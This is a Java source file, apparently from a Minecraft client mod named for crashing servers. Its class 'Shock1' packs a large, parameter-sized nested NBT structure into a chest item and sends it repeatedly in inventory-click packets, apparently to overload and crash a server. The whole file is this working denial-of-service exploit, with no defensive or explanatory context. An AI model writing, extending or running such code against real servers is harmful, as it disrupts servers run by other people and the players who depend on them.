package com.baosmp.baocrashv10.modules;
import it.unimi.dsi.fastutil.ints.Int2ObjectMaps;
import net.minecraft.item.ItemStack; import net.minecraft.item.Items;
import net.minecraft.nbt.NbtCompound; import net.minecraft.nbt.NbtList;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.screen.slot.SlotActionType;
import net.minecraft.component.DataComponentTypes; import net.minecraft.component.type.NbtComponent;
import com.baosmp.baocrashv10.helpers.PacketHelper;
public class Shock1 {
    public static void send(int packets, int size, int scales) {
        NbtCompound root = new NbtCompound(); NbtList chests = new NbtList();
        for (int i = 0; i < scales; i++) {
            NbtList skulls = new NbtList();
            for (int j = 0; j < size; j++) { NbtCompound s = new NbtCompound(); s.putString("Name", "A".repeat(50)); skulls.add(s); }
            NbtCompound c = new NbtCompound(); c.put("Items", skulls); chests.add(c);
        }
        root.put("BlockEntityTag", chests);
        ItemStack stack = new ItemStack(Items.CHEST);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(root));
        for (int i = 0; i < packets; i++) PacketHelper.send(new ClickSlotC2SPacket(0, 0, 1, 1, SlotActionType.PICKUP, stack, Int2ObjectMaps.emptyMap()));
    }
}